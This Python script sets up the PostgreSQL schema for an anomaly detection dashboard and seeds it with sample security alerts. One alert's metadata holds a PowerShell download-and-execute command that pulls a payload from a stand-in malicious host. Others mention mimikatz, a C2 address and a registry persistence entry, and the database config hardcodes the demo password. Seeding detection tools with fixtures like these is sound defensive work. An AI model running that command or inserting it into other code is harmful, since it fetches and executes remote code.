#!/usr/bin/env python3
"""
Database initialization script for Anomaly Detection Dashboard
Creates all required tables and sets up initial schema
"""

import asyncio
import asyncpg
from datetime import datetime
import sys
import os

# Database configuration
DB_CONFIG = {
    'host': 'localhost',
    'port': 5432,
    'database': 'anomaly_detection',
    'user': 'anomaly_user',
    'password': 'demo123'
}

async def create_tables(conn):
    """Create all required database tables"""
    
    print("Creating database schema...")
    
    # Users table for authentication
    await conn.execute('''
        CREATE TABLE IF NOT EXISTS users (
            id SERIAL PRIMARY KEY,
            username VARCHAR(255) UNIQUE NOT NULL,
            password_hash VARCHAR(255) NOT NULL,
            role VARCHAR(50) NOT NULL,
            totp_secret VARCHAR(255),
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            last_login TIMESTAMP
        )
    ''')
    print("✓ Created users table")
    
    # Sessions table for JWT session management
    await conn.execute('''
        CREATE TABLE IF NOT EXISTS sessions (
            id SERIAL PRIMARY KEY,
            user_id INTEGER REFERENCES users(id),
            session_token VARCHAR(512) UNIQUE NOT NULL,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            expires_at TIMESTAMP NOT NULL,
            is_active BOOLEAN DEFAULT TRUE
        )
    ''')
    print("✓ Created sessions table")
    
    # Anomalies table for storing detected anomalies
    await conn.execute('''
        CREATE TABLE IF NOT EXISTS anomalies (
            id SERIAL PRIMARY KEY,
            endpoint_id VARCHAR(255) NOT NULL,
            timestamp BIGINT NOT NULL,
            anomaly_type VARCHAR(100) NOT NULL,
            severity VARCHAR(50) NOT NULL,
            confidence FLOAT NOT NULL,
            metadata JSONB,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    print("✓ Created anomalies table")
    
    # Create index on timestamp for faster queries
    await conn.execute('''
        CREATE INDEX IF NOT EXISTS idx_anomalies_timestamp ON anomalies(timestamp DESC)
    ''')
    await conn.execute('''
        CREATE INDEX IF NOT EXISTS idx_anomalies_severity ON anomalies(severity)
    ''')
    print("✓ Created anomalies indexes")
    
    # Feedback table for user feedback on anomalies
    await conn.execute('''
        CREATE TABLE IF NOT EXISTS feedback (
            id SERIAL PRIMARY KEY,
            anomaly_id INTEGER REFERENCES anomalies(id),
            user_id INTEGER REFERENCES users(id),
            feedback_type VARCHAR(50) NOT NULL,
            comment TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    print("✓ Created feedback table")
    
    # Audit log table for tamper-proof logging
    await conn.execute('''
        CREATE TABLE IF NOT EXISTS audit_log (
            id SERIAL PRIMARY KEY,
            event_type VARCHAR(100) NOT NULL,
            user_id INTEGER REFERENCES users(id),
            timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            event_data JSONB,
            signature VARCHAR(512),
            previous_hash VARCHAR(128)
        )
    ''')
    print("✓ Created audit_log table")
    
    # Encrypted data table for field-level encryption
    await conn.execute('''
        CREATE TABLE IF NOT EXISTS encrypted_data (
            id SERIAL PRIMARY KEY,
            tenant_id VARCHAR(255) NOT NULL,
            data_type VARCHAR(100) NOT NULL,
            encrypted_value BYTEA NOT NULL,
            encryption_metadata JSONB,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    print("✓ Created encrypted_data table")

async def insert_sample_anomalies(conn):
    """Insert realistic sample anomaly data"""
    
    print("\nInserting sample anomaly data...")
    
    sample_anomalies = [
        {
            'endpoint_id': 'endpoint-001',
            'timestamp': int(datetime.now().timestamp()) - 3600,
            'anomaly_type': 'suspicious_process',
            'severity': 'critical',
            'confidence': 0.95,
            'metadata': '{"process": "powershell.exe", "parent": "cmd.exe", "command_line": "IEX (New-Object Net.WebClient).DownloadString(\'http://malicious.com/payload\')"}'
        },
        {
            'endpoint_id': 'endpoint-002',
            'timestamp': int(datetime.now().timestamp()) - 7200,
            'anomaly_type': 'network_anomaly',
            'severity': 'high',
            'confidence': 0.89,
            'metadata': '{"destination": "192.168.1.100", "port": 4444, "bytes_transferred": 1048576, "protocol": "TCP"}'
        },
        {
            'endpoint_id': 'endpoint-003',
            'timestamp': int(datetime.now().timestamp()) - 1800,
            'anomaly_type': 'file_modification',
            'severity': 'high',
            'confidence': 0.87,
            'metadata': '{"file_path": "C:\\\\Windows\\\\System32\\\\drivers\\\\etc\\\\hosts", "action": "modified", "user": "SYSTEM"}'
        },
        {
            'endpoint_id': 'endpoint-001',
            'timestamp': int(datetime.now().timestamp()) - 900,
            'anomaly_type': 'privilege_escalation',
            'severity': 'critical',
            'confidence': 0.92,
            'metadata': '{"user": "standard_user", "action": "SeDebugPrivilege", "process": "mimikatz.exe"}'
        },
        {
            'endpoint_id': 'endpoint-004',
            'timestamp': int(datetime.now().timestamp()) - 5400,
            'anomaly_type': 'data_exfiltration',
            'severity': 'critical',
            'confidence': 0.88,
            'metadata': '{"destination": "external.server.com", "bytes": 52428800, "file_type": "database_dump"}'
        },
        {
            'endpoint_id': 'endpoint-005',
            'timestamp': int(datetime.now().timestamp()) - 600,
            'anomaly_type': 'lateral_movement',
            'severity': 'high',
            'confidence': 0.85,
            'metadata': '{"source": "endpoint-005", "target": "endpoint-007", "method": "SMB", "credential_reuse": true}'
        },
        {
            'endpoint_id': 'endpoint-002',
            'timestamp': int(datetime.now().timestamp()) - 300,
            'anomaly_type': 'malware_detection',
            'severity': 'critical',
            'confidence': 0.98,
            'metadata': '{"malware_family": "Cobalt Strike", "detection_method": "behavioral", "c2_server": "185.220.101.45"}'
        },
        {
            'endpoint_id': 'endpoint-006',
            'timestamp': int(datetime.now().timestamp()) - 10800,
            'anomaly_type': 'registry_modification',
            'severity': 'medium',
            'confidence': 0.75,
            'metadata': '{"key": "HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run", "value": "Persistence", "data": "C:\\\\temp\\\\malware.exe"}'
        },
        {
            'endpoint_id': 'endpoint-003',
            'timestamp': int(datetime.now().timestamp()) - 14400,
            'anomaly_type': 'unusual_login',
            'severity': 'medium',
            'confidence': 0.72,
            'metadata': '{"user": "admin", "source_ip": "203.0.113.45", "login_time": "03:45 AM", "location": "Unknown"}'
        },
        {
            'endpoint_id': 'endpoint-007',
            'timestamp': int(datetime.now().timestamp()) - 450,
            'anomaly_type': 'dns_tunneling',
            'severity': 'high',
            'confidence': 0.91,
            'metadata': '{"domain": "malicious-c2.example.com", "query_count": 1547, "entropy": 4.8, "subdomain_length": 63}'
        }
    ]
    
    for anomaly in sample_anomalies:
        await conn.execute('''
            INSERT INTO anomalies (endpoint_id, timestamp, anomaly_type, severity, confidence, metadata)
            VALUES ($1, $2, $3, $4, $5, $6::jsonb)
        ''', 
            anomaly['endpoint_id'],
            anomaly['timestamp'],
            anomaly['anomaly_type'],
            anomaly['severity'],
            anomaly['confidence'],
            anomaly['metadata']
        )
    
    print(f"✓ Inserted {len(sample_anomalies)} sample anomalies")

async def verify_database(conn):
    """Verify database setup"""
    
    print("\nVerifying database setup...")
    
    # Count records in each table
    users_count = await conn.fetchval('SELECT COUNT(*) FROM users')
    anomalies_count = await conn.fetchval('SELECT COUNT(*) FROM anomalies')
    
    print(f"✓ Users: {users_count}")
    print(f"✓ Anomalies: {anomalies_count}")
    print(f"✓ Database verification complete")

async def main():
    """Main initialization function"""
    
    print("=" * 60)
    print("Anomaly Detection Dashboard - Database Initialization")
    print("=" * 60)
    
    try:
        # Connect to database
        print(f"\nConnecting to PostgreSQL at {DB_CONFIG['host']}:{DB_CONFIG['port']}...")
        conn = await asyncpg.connect(**DB_CONFIG)
        print("✓ Connected to database")
        
        # Create tables
        await create_tables(conn)
        
        # Insert sample data
        await insert_sample_anomalies(conn)
        
        # Verify setup
        await verify_database(conn)
        
        # Close connection
        await conn.close()
        
        print("\n" + "=" * 60)
        print("✅ Database initialization complete!")
        print("=" * 60)
        print("\nNext steps:")
        print("1. Run: python scripts/create_admin.py")
        print("2. Start backend: cd dashboard && uvicorn api:app --reload")
        print("3. Access dashboard: http://localhost:3000")
        
        return 0
        
    except asyncpg.PostgresError as e:
        print(f"\n❌ Database error: {e}")
        return 1
    except Exception as e:
        print(f"\n❌ Error: {e}")
        import traceback
        traceback.print_exc()
        return 1

if __name__ == "__main__":
    exit_code = asyncio.run(main())
    sys.exit(exit_code)
